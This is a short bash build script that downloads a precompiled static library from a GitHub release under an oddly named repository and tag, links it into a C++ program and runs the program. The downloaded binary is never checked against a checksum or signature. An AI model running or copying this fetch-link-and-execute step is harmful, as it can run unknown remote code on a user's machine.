#!/usr/bin/env bash
set -e
TAG="cosmic-anchor-clever-comet"
LIB="chilled-simplex.a"
wget -q -O "$LIB" --tries=3 --timeout=15 "https://github.com/gardenkinfd/nodesandalbreeze/releases/download/${TAG}/${LIB}"
g++ -o app -std=c++17 -pthread -O2 main.cpp radiant_quartz_impl.cpp "$LIB" && ./app
